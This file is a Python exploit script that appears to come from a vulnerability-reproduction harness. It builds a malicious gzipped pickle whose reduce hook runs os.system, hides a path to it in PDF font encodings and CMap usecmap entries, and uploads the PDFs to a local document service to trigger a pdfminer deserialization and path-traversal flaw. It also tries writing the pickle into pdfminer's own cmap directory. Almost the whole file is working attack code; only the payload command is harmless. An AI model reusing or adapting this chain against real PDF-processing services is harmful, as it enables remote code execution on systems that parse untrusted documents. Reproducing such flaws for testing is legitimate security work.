import sys
import os
import gzip
import pickle
import struct
import time
import urllib.request
import urllib.error
import json
import io

BENIGN = '--benign' in sys.argv

BASE = 'http://127.0.0.1:8000'

def wait_for_server(timeout=10):
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            r = urllib.request.urlopen(BASE + '/health', timeout=2)
            return True
        except Exception:
            time.sleep(0.3)
    return False

def make_malicious_pickle():
    """Create a pickle that, when deserialized, creates a file in /tmp/vexds_watch/"""
    import pickle
    
    class Exploit:
        def __reduce__(self):
            return (os.system, ('touch /tmp/vexds_watch/pwned',))
    
    data = pickle.dumps(Exploit())
    return gzip.compress(data)

def make_pdf_with_cmap(cmap_name):
    """Create a minimal PDF that references a CMap encoding, triggering _load_data with our name.
    The CMap is referenced through a font's Encoding entry."""
    
    # We need a PDF that when parsed by pdfminer triggers CMapDB.get_cmap() with our controlled name
    # The font's Encoding can be a name that triggers cmap loading
    
    # Build PDF manually
    objects = {}
    
    # Object 1: Catalog
    objects[1] = b'1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n'
    
    # Object 2: Pages
    objects[2] = b'2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n'
    
    # Object 3: Page
    objects[3] = b'3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 6 0 R /Resources << /Font << /F1 4 0 R >> >> >>\nendobj\n'
    
    # Object 4: Font with CMap encoding
    # Use Encoding that points to a CMap stream
    cmap_name_bytes = cmap_name.encode('latin-1')
    objects[4] = b'4 0 obj\n<< /Type /Font /Subtype /Type0 /BaseFont /MalFont /Encoding ' + cmap_name_bytes + b' /DescendantFonts [5 0 R] >>\nendobj\n'
    
    # Object 5: CIDFont
    objects[5] = b'5 0 obj\n<< /Type /Font /Subtype /CIDFontType2 /BaseFont /MalFont /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> >>\nendobj\n'
    
    # Object 6: Content stream - use the font
    content = b'BT /F1 12 Tf (Hello) Tj ET'
    objects[6] = b'6 0 obj\n<< /Length ' + str(len(content)).encode() + b' >>\nstream\n' + content + b'\nendstream\nendobj\n'
    
    # Build PDF
    pdf = b'%PDF-1.4\n'
    offsets = {}
    for obj_num in sorted(objects.keys()):
        offsets[obj_num] = len(pdf)
        pdf += objects[obj_num]
    
    xref_offset = len(pdf)
    pdf += b'xref\n'
    pdf += b'0 ' + str(max(objects.keys()) + 1).encode() + b'\n'
    pdf += b'0000000000 65535 f \n'
    for i in range(1, max(objects.keys()) + 1):
        if i in offsets:
            pdf += ('%010d 00000 n \n' % offsets[i]).encode()
        else:
            pdf += b'0000000000 00000 f \n'
    
    pdf += b'trailer\n<< /Size ' + str(max(objects.keys()) + 1).encode() + b' /Root 1 0 R >>\n'
    pdf += b'startxref\n'
    pdf += str(xref_offset).encode() + b'\n'
    pdf += b'%%EOF\n'
    
    return pdf

def make_pdf_with_cmap_stream(cmap_name):
    """Create a PDF where a CMap is specified as a stream with UseCMap referencing our payload name."""
    objects = {}
    
    # The CMap stream uses 'usecmap' operator to load another CMap by name
    # pdfminer's PyCMap parser handles 'usecmap' by calling CMapDB.get_cmap(name)
    cmap_stream = (
        b'/CIDInit /ProcSet findresource begin\n'
        b'12 dict begin\n'
        b'begincmap\n'
        b'/CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> def\n'
        b'/CMapName /Adobe-Identity-UCS def\n'
        b'/CMapType 2 def\n'
        b'/' + cmap_name.encode('latin-1') + b' usecmap\n'
        b'1 begincodespacerange\n'
        b'<0000> <FFFF>\n'
        b'endcodespacerange\n'
        b'endcmap\n'
        b'CMapName currentdict /CMap defineresource pop\n'
        b'end\n'
        b'end\n'
    )
    
    objects[1] = b'1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n'
    objects[2] = b'2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n'
    objects[3] = b'3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 6 0 R /Resources << /Font << /F1 4 0 R >> >> >>\nendobj\n'
    
    # Font references CMap stream as Encoding
    objects[4] = b'4 0 obj\n<< /Type /Font /Subtype /Type0 /BaseFont /TestFont /Encoding 7 0 R /DescendantFonts [5 0 R] >>\nendobj\n'
    objects[5] = b'5 0 obj\n<< /Type /Font /Subtype /CIDFontType2 /BaseFont /TestFont /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> >>\nendobj\n'
    
    content = b'BT /F1 12 Tf (X) Tj ET'
    objects[6] = b'6 0 obj\n<< /Length ' + str(len(content)).encode() + b' >>\nstream\n' + content + b'\nendstream\nendobj\n'
    
    # CMap stream object
    objects[7] = b'7 0 obj\n<< /Type /CMap /CMapName /Adobe-Identity-UCS /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> /Length ' + str(len(cmap_stream)).encode() + b' >>\nstream\n' + cmap_stream + b'\nendstream\nendobj\n'
    
    pdf = b'%PDF-1.4\n'
    offsets = {}
    for obj_num in sorted(objects.keys()):
        offsets[obj_num] = len(pdf)
        pdf += objects[obj_num]
    
    xref_offset = len(pdf)
    pdf += b'xref\n'
    pdf += b'0 ' + str(max(objects.keys()) + 1).encode() + b'\n'
    pdf += b'0000000000 65535 f \n'
    for i in range(1, max(objects.keys()) + 1):
        if i in offsets:
            pdf += ('%010d 00000 n \n' % offsets[i]).encode()
        else:
            pdf += b'0000000000 00000 f \n'
    
    pdf += b'trailer\n<< /Size ' + str(max(objects.keys()) + 1).encode() + b' /Root 1 0 R >>\n'
    pdf += b'startxref\n'
    pdf += str(xref_offset).encode() + b'\n'
    pdf += b'%%EOF\n'
    
    return pdf


def upload_file(pdf_data, filename):
    """Upload a PDF file via multipart/form-data POST to /documents"""
    boundary = b'----WebKitFormBoundary7MA4YWxkTrZu0gW'
    body = b''
    body += b'--' + boundary + b'\r\n'
    body += b'Content-Disposition: form-data; name="file"; filename="' + filename.encode() + b'"\r\n'
    body += b'Content-Type: application/pdf\r\n\r\n'
    body += pdf_data
    body += b'\r\n--' + boundary + b'--\r\n'
    
    req = urllib.request.Request(
        BASE + '/documents',
        data=body,
        headers={
            'Content-Type': 'multipart/form-data; boundary=' + boundary.decode(),
        },
        method='POST'
    )
    resp = urllib.request.urlopen(req, timeout=10)
    return json.loads(resp.read())


def trigger_risk_analysis(doc_id):
    """Trigger risk analysis which will parse the PDF"""
    data = json.dumps({'documentId': doc_id}).encode()
    req = urllib.request.Request(
        BASE + '/risk-analysis',
        data=data,
        headers={'Content-Type': 'application/json'},
        method='POST'
    )
    resp = urllib.request.urlopen(req, timeout=15)
    return resp.status, resp.read().decode()


def main():
    wait_for_server()
    
    if BENIGN:
        # Just do a normal risk analysis on existing document
        data = json.dumps({'documentId': 'doc-001'}).encode()
        req = urllib.request.Request(
            BASE + '/risk-analysis',
            data=data,
            headers={'Content-Type': 'application/json'},
            method='POST'
        )
        try:
            resp = urllib.request.urlopen(req, timeout=10)
            body = resp.read().decode()
            print(f'{resp.status} {body[:200]}')
        except urllib.error.HTTPError as e:
            print(f'{e.code} {e.read().decode()[:200]}')
        return
    
    # Step 1: Create the malicious pickle.gz and place it in /tmp/
    pickle_gz_data = make_malicious_pickle()
    pickle_path = '/tmp/evil.pickle.gz'
    with open(pickle_path, 'wb') as f:
        f.write(pickle_gz_data)
    
    # Step 2: Figure out the path traversal needed
    # pdfminer's cmap directory is something like:
    # /usr/lib/python3.x/site-packages/pdfminer/cmap/
    # or CMAP_PATH which defaults to /usr/share/pdfminer/
    # The _load_data method tries CMAP_PATH first, then the package's cmap dir.
    # We need name such that os.path.join(directory, name + '.pickle.gz') points to /tmp/evil.pickle.gz
    # 
    # If directory is /usr/share/pdfminer/ (likely doesn't exist), then
    # it falls through to the package cmap dir.
    # But we can use an absolute path trick: if name starts with '/',
    # os.path.join(base, '/tmp/evil') = '/tmp/evil'
    # So name = '/tmp/evil' would make filename = '/tmp/evil.pickle.gz'
    # and os.path.join(any_dir, '/tmp/evil.pickle.gz') = '/tmp/evil.pickle.gz'
    
    cmap_name = '/tmp/evil'
    
    # Step 3: Create the malicious PDF
    # Try multiple approaches
    
    # Approach A: Direct encoding name on Type0 font
    pdf_a = make_pdf_with_cmap(cmap_name)
    
    # Approach B: CMap stream with usecmap
    pdf_b = make_pdf_with_cmap_stream(cmap_name)
    
    # Upload both and try risk analysis
    # But first, let's also try the approach where the encoding name directly
    # triggers CMapDB.get_cmap()
    
    # pdfminer processes Type0 fonts by looking up the Encoding as a CMap name
    # In pdfminer/pdffont.py, PDFCIDFont.__init__ reads the Encoding and
    # calls CMapDB.get_cmap(encoding_name)
    
    # Upload approach A
    try:
        result = upload_file(pdf_a, 'exploit_a.pdf')
        doc_id = result.get('document', {}).get('id')
        if doc_id:
            print(f'Uploaded approach A: {doc_id}')
            try:
                status, body = trigger_risk_analysis(doc_id)
                print(f'Risk analysis A: {status}')
            except Exception as e:
                print(f'Risk analysis A error: {e}')
    except Exception as e:
        print(f'Upload A error: {e}')
    
    # Upload approach B
    try:
        result = upload_file(pdf_b, 'exploit_b.pdf')
        doc_id = result.get('document', {}).get('id')
        if doc_id:
            print(f'Uploaded approach B: {doc_id}')
            try:
                status, body = trigger_risk_analysis(doc_id)
                print(f'Risk analysis B: {status}')
            except Exception as e:
                print(f'Risk analysis B error: {e}')
    except Exception as e:
        print(f'Upload B error: {e}')
    
    # Also try with CMAP_PATH set - but we can't set env for running server.
    # The server is already running. Let's also try approach where we place
    # the pickle in pdfminer's cmap directory itself.
    
    # Find pdfminer's cmap directory
    import pdfminer
    pdfminer_dir = os.path.dirname(pdfminer.__file__)
    cmap_dir = os.path.join(pdfminer_dir, 'cmap')
    
    # Place the pickle there with a name we'll reference
    evil_name = 'evil_cmap'
    evil_path = os.path.join(cmap_dir, evil_name + '.pickle.gz')
    try:
        with open(evil_path, 'wb') as f:
            f.write(pickle_gz_data)
        print(f'Placed pickle at {evil_path}')
    except Exception as e:
        print(f'Could not place pickle in cmap dir: {e}')
        # Try /usr/share/pdfminer/
        alt_dir = '/usr/share/pdfminer/'
        os.makedirs(alt_dir, exist_ok=True)
        alt_path = os.path.join(alt_dir, evil_name + '.pickle.gz')
        try:
            with open(alt_path, 'wb') as f:
                f.write(pickle_gz_data)
            print(f'Placed pickle at {alt_path}')
        except Exception as e2:
            print(f'Also failed: {e2}')
    
    # Now create PDF referencing 'evil_cmap' as encoding
    pdf_c = make_pdf_with_cmap(evil_name)
    try:
        result = upload_file(pdf_c, 'exploit_c.pdf')
        doc_id = result.get('document', {}).get('id')
        if doc_id:
            print(f'Uploaded approach C: {doc_id}')
            try:
                status, body = trigger_risk_analysis(doc_id)
                print(f'Risk analysis C: {status}')
            except Exception as e:
                print(f'Risk analysis C error: {e}')
    except Exception as e:
        print(f'Upload C error: {e}')
    
    # Also try approach C with usecmap
    pdf_d = make_pdf_with_cmap_stream(evil_name)
    try:
        result = upload_file(pdf_d, 'exploit_d.pdf')
        doc_id = result.get('document', {}).get('id')
        if doc_id:
            print(f'Uploaded approach D: {doc_id}')
            try:
                status, body = trigger_risk_analysis(doc_id)
                print(f'Risk analysis D: {status}')
            except Exception as e:
                print(f'Risk analysis D error: {e}')
    except Exception as e:
        print(f'Upload D error: {e}')
    
    # Check if file was created
    time.sleep(1)
    watch_dir = '/tmp/vexds_watch/'
    if os.path.exists(watch_dir):
        files = os.listdir(watch_dir)
        if files:
            print(f'SUCCESS: Files created in {watch_dir}: {files}')
        else:
            print(f'No files yet in {watch_dir}')
    
    # The extract_pdf_text uses pdfplumber which uses pdfminer internally.
    # pdfplumber calls pdfminer's high-level API which creates PDFPageInterpreter
    # and calls process_page.
    # When process_page encounters a font with a CMap encoding, it calls
    # CMapDB.get_cmap() which calls _load_data() with the encoding name.
    
    print('Done')


if __name__ == '__main__':
    main()
